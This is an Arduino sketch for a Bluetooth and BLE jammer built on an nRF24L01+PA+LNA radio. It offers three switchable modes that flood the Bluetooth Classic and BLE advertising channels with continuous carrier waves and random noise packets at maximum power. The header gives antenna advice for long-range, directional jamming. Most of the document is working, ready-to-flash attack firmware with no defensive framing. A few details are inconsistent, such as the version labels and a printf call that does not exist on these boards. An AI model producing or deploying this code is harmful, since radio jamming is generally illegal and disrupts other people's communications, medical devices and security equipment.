// ============================================================
//  Bluetooth Jammer — Version 4: Arduino Nano/Uno + nRF24L01+PA+LNA
//  Method : Multi-mode 2.4GHz jam (carrier + packet + sweep)
//  Board  : Arduino Nano / Uno / Pro Mini
//  Module : nRF24L01+PA+LNA (the one with the big external antenna)
// ============================================================
//
//  THIS IS THE MOST POWERFUL VERSION:
//    nRF24L01+PA+LNA has:
//    - PA  = Power Amplifier (+20dBm TX, 100mW)
//    - LNA = Low Noise Amplifier (better RX sensitivity)
//    - SMA connector for external antenna
//    - TX range: up to 1000m in open space
//
//  THREE JAM MODES (switch via Serial command):
//    Mode 1: SWEEP   — fast channel hop, constant carrier per channel
//    Mode 2: FLOOD   — stay on one band, max packet rate
//    Mode 3: WAVE    — slow sweep with long dwell (heavy disruption)
//
//  ANTENNA RECOMMENDATIONS:
//    - 2.4GHz omnidirectional stick: 5dBi, covers 360°
//    - 2.4GHz directional patch: 8dBi, focused beam
//    - 2.4GHz panel antenna: 14dBi, long-range focused
//    All must be SMA female (the nRF24+PA+LNA has SMA male jack)
//
//  POWER REQUIREMENT:
//    nRF24L01+PA+LNA at max power draws ~130mA at 3.3V.
//    Arduino 3.3V pin is only rated 50mA — NOT ENOUGH.
//    Solution: Use an AMS1117-3.3 or LD33V regulator powered
//    from Arduino's 5V (from USB or external supply).
//    Add 100µF + 10µF caps across the 3.3V supply to nRF24.
//
//  WIRING:
//    See README.md for full wiring diagram with power regulator.
//
//  LIBRARIES:
//    RF24 by TMRh20 (Library Manager: search "RF24")
// ============================================================

#include <Arduino.h>
#include <SPI.h>
#include <RF24.h>
#include <nRF24L01.h>

// ── Pins (Arduino Nano/Uno hardware SPI) ────────────────────
#define PIN_CE    9
#define PIN_CSN   10
// SCK  = 13 (hardware SPI)
// MOSI = 11 (hardware SPI)
// MISO = 12 (hardware SPI)

RF24 radio(PIN_CE, PIN_CSN);

// ── Bluetooth Channel Map ───────────────────────────────────
// nRF24 ch N = 2400+N MHz
// BT Classic: 2–80 (2402–2480 MHz)
// BLE adv: ch2 (2402), ch26 (2426), ch80 (2480)

#define NUM_BT_CH  79
#define NUM_BLE_CH  3

const uint8_t bleCh[]  = {2, 26, 80};
const uint8_t btCh[NUM_BT_CH] = {
  2,  3,  4,  5,  6,  7,  8,  9, 10, 11, 12, 13, 14, 15,
  16, 17, 18, 19, 20, 21, 22, 23, 24, 25, 26, 27, 28, 29,
  30, 31, 32, 33, 34, 35, 36, 37, 38, 39, 40, 41, 42, 43,
  44, 45, 46, 47, 48, 49, 50, 51, 52, 53, 54, 55, 56, 57,
  58, 59, 60, 61, 62, 63, 64, 65, 66, 67, 68, 69, 70, 71,
  72, 73, 74, 75, 76, 77, 78, 79, 80
};

// ── Jam Modes ───────────────────────────────────────────────
enum JamMode { SWEEP, FLOOD, WAVE, IDLE };
JamMode activeMode = SWEEP;

// ── State ───────────────────────────────────────────────────
int     chIdx       = 0;
uint8_t noisePkt[32];
uint32_t pktCount   = 0;
unsigned long tLast = 0;

// ── nRF24 register direct access ────────────────────────────
void writeReg(uint8_t reg, uint8_t val) {
  digitalWrite(PIN_CSN, LOW);
  SPI.transfer(0x20 | (reg & 0x1F));
  SPI.transfer(val);
  digitalWrite(PIN_CSN, HIGH);
}

// ── Constant carrier wave on current channel ─────────────────
// nRF24 datasheet section 6.5:
// Set CONT_WAVE=1 and PLL_LOCK=1 in RF_SETUP, then CE=HIGH
void startCarrier(uint8_t channel) {
  radio.stopListening();
  radio.setChannel(channel);
  delayMicroseconds(130);
  // RF_SETUP: CONT_WAVE(7)=1 | PLL_LOCK(4)=1 | RF_DR_LOW(5)=1 | RF_PWR(2:1)=11
  writeReg(RF_SETUP, 0b10110110);
  // 0b10110110 = CONT_WAVE | RF_DR_LOW | PLL_LOCK | RF_PWR_MAX
  digitalWrite(PIN_CE, HIGH);
}

void stopCarrier() {
  digitalWrite(PIN_CE, LOW);
  writeReg(RF_SETUP, 0b00000110); // back to max power, no carrier
}

// ── Send noise packet ────────────────────────────────────────
void sendNoise(uint8_t channel) {
  stopCarrier();
  radio.setChannel(channel);
  for (int i = 0; i < 32; i++) noisePkt[i] = random(0, 256);
  radio.writeFast(noisePkt, 32, true);
  pktCount++;
}

// ── SWEEP MODE ───────────────────────────────────────────────
// Fast sweep: carrier wave 500µs per channel across all BT channels
// Priority on BLE adv channels (1ms each)
void doSweep() {
  // BLE adv channels first
  for (int i = 0; i < 3; i++) {
    startCarrier(bleCh[i]);
    delayMicroseconds(1000);
    stopCarrier();
    sendNoise(bleCh[i]);
  }
  // Then one BT Classic channel per call
  startCarrier(btCh[chIdx]);
  delayMicroseconds(500);
  stopCarrier();
  sendNoise(btCh[chIdx]);
  chIdx = (chIdx + 1) % NUM_BT_CH;
}

// ── FLOOD MODE ───────────────────────────────────────────────
// Stay on 2.4GHz center, hammer with max packet rate
// Best for jamming everything in a small area
void doFlood() {
  static uint8_t floodCh = 2;
  // Rotate through BLE adv channels only — most disruptive
  startCarrier(floodCh);
  delayMicroseconds(300);
  stopCarrier();
  sendNoise(floodCh);
  sendNoise(floodCh);
  sendNoise(floodCh);
  floodCh = bleCh[(chIdx++) % 3];
}

// ── WAVE MODE ────────────────────────────────────────────────
// Slow sweep, long dwell per channel
// More thorough, covers each BT channel for 5ms
void doWave() {
  uint8_t ch = btCh[chIdx];
  startCarrier(ch);
  delay(5);  // 5ms on this channel
  stopCarrier();
  sendNoise(ch);
  chIdx = (chIdx + 1) % NUM_BT_CH;
}

// ── Serial command handler ───────────────────────────────────
void handleSerial() {
  if (!Serial.available()) return;
  String cmd = Serial.readStringUntil('\n');
  cmd.trim();

  if (cmd == "sweep") {
    activeMode = SWEEP;
    Serial.println("[MODE] SWEEP — fast hop across all BT channels");
  } else if (cmd == "flood") {
    activeMode = FLOOD;
    Serial.println("[MODE] FLOOD — hammer BLE adv channels");
  } else if (cmd == "wave") {
    activeMode = WAVE;
    Serial.println("[MODE] WAVE — slow deep sweep 5ms/channel");
  } else if (cmd == "stop") {
    activeMode = IDLE;
    stopCarrier();
    Serial.println("[MODE] IDLE — stopped");
  } else if (cmd == "status") {
    const char* names[] = {"SWEEP","FLOOD","WAVE","IDLE"};
    Serial.printf("[STATUS] Mode: %s | Pkts: %u | Channel: %d\n",
      names[activeMode], pktCount, btCh[chIdx]);
  } else if (cmd.length() > 0) {
    Serial.println("[CMD] sweep / flood / wave / stop / status");
  }
}

// ── Setup ───────────────────────────────────────────────────
void setup() {
  Serial.begin(115200);
  Serial.println("\n========================================");
  Serial.println("  BT Jammer v1.0 — Arduino + nRF24+PA+LNA");
  Serial.println("========================================");
  Serial.println("[CMD] sweep / flood / wave / stop / status");

  randomSeed(analogRead(A0));

  if (!radio.begin()) {
    Serial.println("[ERR] nRF24L01 not found — check wiring!");
    while (true) {
      digitalWrite(LED_BUILTIN, !digitalRead(LED_BUILTIN));
      delay(100);
    }
  }

  // Maximum aggression settings
  radio.setPALevel(RF24_PA_MAX);           // +20dBm (with PA module)
  radio.setDataRate(RF24_250KBPS);         // 250kbps = widest spread
  radio.setAutoAck(false);                 // no ACKs
  radio.setRetries(0, 0);
  radio.setCRCLength(RF24_CRC_DISABLED);   // no CRC
  radio.setPayloadSize(32);
  radio.openWritingPipe((uint8_t*)"JAMJJ");
  radio.stopListening();
  radio.powerUp();

  // Disable auto-ack via direct register
  writeReg(EN_AA, 0x00);
  writeReg(SETUP_RETR, 0x00);

  Serial.println("[nRF24] Initialized at max power (+20dBm with PA)");
  Serial.println("[JAM ] Default mode: SWEEP — starting...\n");
}

// ── Loop ────────────────────────────────────────────────────
void loop() {
  handleSerial();

  switch (activeMode) {
    case SWEEP: doSweep();  break;
    case FLOOD: doFlood();  break;
    case WAVE:  doWave();   break;
    case IDLE:  delay(100); break;
  }

  if (millis() - tLast > 3000) {
    tLast = millis();
    const char* names[] = {"SWEEP","FLOOD","WAVE","IDLE"};
    Serial.printf("[JAM ] Mode:%s Ch:%2d Pkts:%6u\n",
      names[activeMode], btCh[chIdx], pktCount);
  }
}
